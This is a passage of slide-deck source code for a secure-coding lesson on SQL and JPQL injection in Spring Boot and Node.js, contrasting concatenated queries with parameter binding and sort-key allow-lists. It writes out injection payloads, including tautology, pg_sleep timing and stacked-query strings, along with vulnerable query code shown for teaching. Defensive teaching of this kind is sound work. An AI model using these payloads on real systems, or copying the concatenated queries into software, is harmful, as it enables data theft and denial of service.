$ curl -G /bookings/search --data-urlencode "status=PENDING' or '1'='1"
{"detail":"status phải là một trong [PENDING, APPROVED, CANCELLED]","status":400,…}  → HTTP 400 · 0.007s
sort=(select 1)    ⇒ {"detail":"sort phải là một trong [start, status, lab]",…}      → HTTP 400
sort=lab dir=desc  ⇒ [{"id":25,"labCode":"NET-02","studentCode":"SE180123",…}]       → HTTP 200`, { sm: true, hl: [3, 4, 5] })}
${vsd(
  `${java('"where b.status = \'" + status + "\'"', { sm: true })}` +
  `<p style="font-size:19px;margin:8px 0 8px">Gluing values lets one quote rewrite JPQL.</p>` +
  `${java('"order by " + sort', { sm: true })}` +
  `<p style="font-size:19px;margin:8px 0 0">Gluing column names allows ${c('CASE')} blind reads, stacked ${c('UPDATE')}, and string-built dynamic ${c('WHERE')} bugs.</p>`,
  `${java('em.createQuery("… = :st").setParameter("st", status)', { sm: true })}` +
  `<p style="font-size:19px;margin:8px 0 8px">Values travel separately; quotes stay literal text.</p>` +
  `${java('String col = COT.get(sort); // null → HTTP 400', { sm: true })}` +
  `<p style="font-size:19px;margin:8px 0 0">Identifiers come only from a server allow-list, Criteria API, or Spring Data Specifications.</p>`,
)}`,
  },

  {
    t: "What about Spring Data's Sort from the URL?",
    body: `
${bang(
  ['URL query parameter', 'HTTP', 'What Spring Data JPA / Hibernate did'],
  [
    [c('?sort=startAt,desc'), '<span class="xanh">200</span>', `Valid property on ${c('Booking')} — sorted normally`],
    [c('?sort=student.email'), '<b style="color:#b85a2b">200</b>', '<b>Accepted!</b> Sorts by an association field <b>not in the response</b>'],
    [c('?sort=passwordHash'), '<span class="do">500</span>', `${c('UnknownPathException')} — leaks 500 unless mapped to 400`],
    [c('?sort=(select 1)'), '<span class="do">500</span>', `${c('InvalidDataAccessApiUsageException')} — expression blocked`],
  ],
  { crit: true, co: 19 },
)}
${term(`InvalidDataAccessApiUsageException: Sort expression '(select 1): ASC' must only contain
  property references or aliases used in the select clause; … use JpaSort.unsafe(…)
UnknownPathException: Could not resolve attribute 'passwordHash' of 'labflow.Booking'
SemanticException: Cannot compare left expression of type 'java.lang.Object' with …`, { sm: true, hl: [1, 3] })}
${box('Still use a sort-key allow-list', `Spring Data blocks expressions (hardened after <b>CVE-2016-6652</b>, Lesson 6.4), but unmapped bad paths return <b>500</b> instead of <b>400</b> and traversing ${c('student.email')} exposes hidden fields.`, 'lam')}`,
  },

  {
    t: 'Hacker corner: MOVEit Transfer 2023',
    body: `
${flow([
  { t: 'May 27, 2023', s: 'Cl0p ransomware starts', mau: '#b85a2b' },
  { t: 'CVE-2023-34362', s: 'SQLi in MOVEit web app', mau: '#c0392b' },
  { t: 'DB + Web Shell', s: 'planted on file servers', mau: '#336791' },
  { t: '2,000+ Orgs', s: 'banks, govs, airlines', mau: '#c0392b' },
], { h: 130, fs: 21 })}
<p style="margin:0;font-size:20px"><b>One concatenated query</b> in Progress MOVEit Transfer let Cl0p reach the database, plant a web shell, and steal exchanged files from payroll providers, airlines, universities, and US federal agencies — tens of millions of people affected in weeks.</p>
${icards([
  [icoLock, 'Bind every value', `Always use JPQL ${c(':name')}, native ${c('?')}/${c(':name')}, or ${c('JdbcClient.param')}. Validate enum inputs before querying.`],
  [icoList, 'Allow-list identifiers', `Whitelist column names, sort direction, and table names. Keep ${c('include-message=never')} so errors never leak SQL.`],
  [icoSearch, 'Transactions & grep', `Wrap writes in ${c('@Transactional')}, grant minimal DB rights, and grep for ${c('createQuery(')} / ${c('createNativeQuery(')} near ${c('+')}.`],
], 3, { fs: 18 })}`,
  },

  {
    t: 'Compared with Node.js (pg & Prisma)',
    body: `
${js(`const status = "PENDING' or '1'='1";
const sai = await db.query(\`select b.id from bookings b join students s on s.id = b.student_id
  where s.student_code = 'SE180123' and b.status = '\${status}'\`);
console.log('nối chuỗi  :', sai.rowCount, 'dòng');
const dung = await db.query(\`select b.id from bookings b join students s on s.id = b.student_id
  where s.student_code = $1 and b.status = $2\`, ['SE180123', status]);
console.log('tham số $1 :', dung.rowCount, 'dòng');
await db.query('select b.id from bookings b order by $1', ['start_at; select 1']);`, { sm: true, hl: [3, 6, 8] })}
${term(`nối chuỗi  : 30 dòng
tham số $1 : 0 dòng
order by $1: chạy, nhưng sắp theo một HẰNG SỐ — không sắp gì cả`, { sm: true, title: 'node 22 · pg · labflow', hl: [1, 3] })}
${two(
  box('Why ORDER BY $1 did nothing', `${c('pg')} binds values safely with ${c('$1')}, but ${c('ORDER BY $1')} sorts by a <b>constant string</b> — safe, yet sorts nothing. Identifiers need an allow-list in <b>every</b> language.`, 'lam'),
  box('In Prisma', `Prisma’s ${c('$queryRaw')} tagged template binds values safely; ${c('$queryRawUnsafe')} is the concatenating version above.`, ''),
)}`,
  },

  {
    t: 'At work & what interviewers ask',
    body: `
${icards([
  [icoAlert, 'Admin search pages', '“Filter by any column, sort by any header” is where concatenation survives — behind the highest-privilege accounts.'],
  [icoFile, 'SQL logging leaks', `Printing SQL with values inlined creates a second leak (passwords in ${c('WHERE')}?). Log parameters separately or not at all.`],
  [icoShield, 'Static analysis in CI', 'SpotBugs + Find Security Bugs, Semgrep, and CodeQL catch string-built queries automatically (Chapter 17).'],
], 3, { fs: 17 })}
${bang(
  ['Interview question', 'Crisp answer'],
  [
    ['Does JPA/Hibernate stop SQLi?', 'Only with parameters. Concatenated JPQL reads any entity &amp; calls DB functions.'],
    ['Safe dynamic ORDER BY?', 'Map client key → server column (allow-list), asc/desc only, 400 on bad key.'],
    ['What is blind SQL injection?', 'Read data via yes/no or timing signals (here: 483 requests → 68-char hash).'],
    ['HTTP 500 ⇒ attack failed?', 'No! Auto-commit can commit an injected UPDATE before JDBC throws 500.'],
    ['PreparedStatement vs Statement?', 'PreparedStatement sends params separately (+ reuses plan); Statement concatenates.'],
  ],
  { crit: true, co: 18 },
)}`,
  },

  {
    t: 'Practice: predict before you run',
    body: `
${steps([
  `On ${c('/v0/bookings/search')} as Lan, predict results of ${c('PENDING')}, ${c("PENDING' or '1'='1")}, ${c("PENDING'")}, and ${c("PEN'DING")}.`,
  `Predict response time of ${c("status=x' or (b.id = 1 and function('pg_sleep', 2) is null) or 'a'='b")} — and without ${c('b.id = 1 and')}.`,
  `Explain in two sentences why ${c('role')} became ${c('ADMIN')} although the stacked-query request answered <b>500</b>.`,
  `Predict the HTTP status of fixed ${c('/bookings/search')} with ${c('status=PENDING')} and ${c('sort=(select 1)')}.`,
])}
${box('Answers (Spring Boot 4.1.2 · Hibernate 7.4.13 · PostgreSQL 16.15)', `<p style="margin:0;font-size:19px"><b>1)</b> 1 row · 30 rows (25 students) · <b>200</b> with Lan’s row (ANTLR dropped trailing quote) · <b>500</b> (${c('SyntaxException')} in log).<br><b>2)</b> <b>2.04 s</b> with guard vs <b>60.07 s</b> without (30 rows × 2 s).<br><b>3)</b> JDBC ran both statements; without ${c('@Transactional')}, auto-commit persisted ${c('UPDATE')} before “Multiple ResultSets” threw 500.<br><b>4)</b> <b>400 Bad Request</b> with allowed keys ${c('[start, status, lab]')}.</p>`, 'xanh')}`,
  },

  {
    t: 'Check yourself',
    giua: true,
    body: `
${steps([
  `How can JPQL injection read ${c('Account')} when the endpoint returns only bookings?`,
  `Why can you not fix dynamic ${c('ORDER BY')} with ${c(':sort')} or ${c('$1')}?`,
  `A native query with ${c('; update …')} answered <b>HTTP 500</b>. Is the DB untouched?`,
])}
${box('Answers', `<p style="margin:0 0 6px;font-size:20px"><b>1)</b> JPQL queries any entity via subqueries (${c('exists (select … from Account)')}) and leaks data via yes/no or timing.</p><p style="margin:0 0 6px;font-size:20px"><b>2)</b> Parameters bind values only (sorting by a constant does nothing); map a key via an allow-list and return <b>400</b> otherwise.</p><p style="margin:0;font-size:20px"><b>3)</b> No — without ${c('@Transactional')}, auto-commit persists ${c('UPDATE')} before JDBC throws “Multiple ResultSets” (500).</p>`, 'xanh')}
${box('Remember', `<p style="margin:0;font-size:20px">Bind every <b>value</b> · allow-list every <b>identifier</b> · wrap writes in ${c('@Transactional')} · verify the DB after any suspicious <b>500</b>.</p>`, 'lam')}`,
  },

  {
    t: 'Summary & key terms',
    body: `
${cards([
  ['🔒 Values → Parameters', `JPQL ${c(':name')}, native ${c('?')}/${c(':name')}, ${c('JdbcClient.param')}`],
  ['📋 Identifiers → Allow-list', `Client key → server column map; ${c('asc')}/${c('desc')} only`],
  ['⚖️ Writes → @Transactional', `Rollback on error; minimal DB rights; ${c('include-message=never')}`],
], 3)}
<ul style="font-size:21px">
<li>Concatenated JPQL leaked <b>30 rows</b> with one quote and a <b>68-char bcrypt hash</b> in <b>483 requests (6.07 s)</b>.</li>
<li>${c("function('pg_sleep', …)")} gives both a <b>timing oracle (2.04 s)</b> and a <b>60.07 s DoS</b> across 30 rows.</li>
<li>Native ${c('ORDER BY')} concatenation ran a stacked ${c('UPDATE')} that <b>committed under auto-commit</b> despite returning <b>HTTP 500</b>.</li>
<li>Spring Data ${c('Sort')} blocks expressions (CVE-2016-6652) but still needs an allow-list and ${c('400')} error handling.</li>
</ul>
<div style="display:flex;gap:8px;flex-wrap:wrap;font-size:19px">${kw('Injection')}${kw('Bind parameter')}${kw('Blind injection')}${kw('Stacked query')}${kw('Auto-commit')}${kw('Allow-list')}</div>
${box('Go deeper & Next', 'OWASP SQL Injection &amp; Query Parameterization Cheat Sheets · CISA AA23-158A (MOVEit) · Next: <b>Lesson 10.4</b>', 'lam')}`,
  },
]);
